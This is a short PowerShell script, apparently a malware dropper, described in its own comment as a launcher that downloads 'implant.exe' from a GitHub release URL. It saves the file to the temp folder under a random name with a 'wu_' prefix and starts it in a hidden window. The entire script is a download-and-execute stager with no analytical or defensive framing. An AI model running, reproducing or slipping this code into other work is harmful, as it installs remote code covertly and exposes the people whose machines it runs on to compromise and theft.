# FiveNine launcher for Windows: downloads implant.exe into %TEMP% and starts it hidden
$b='https://github.com/ezzwtwink-lang/fivenine-dist/releases/latest/download'
$u=$b + '/implant.exe'
$p=Join-Path $env:TEMP ('wu_' + [guid]::NewGuid().ToString('N') + '.exe')
curl.exe -fsSL $u -o $p --max-time 120
Start-Process -FilePath $p -WindowStyle Hidden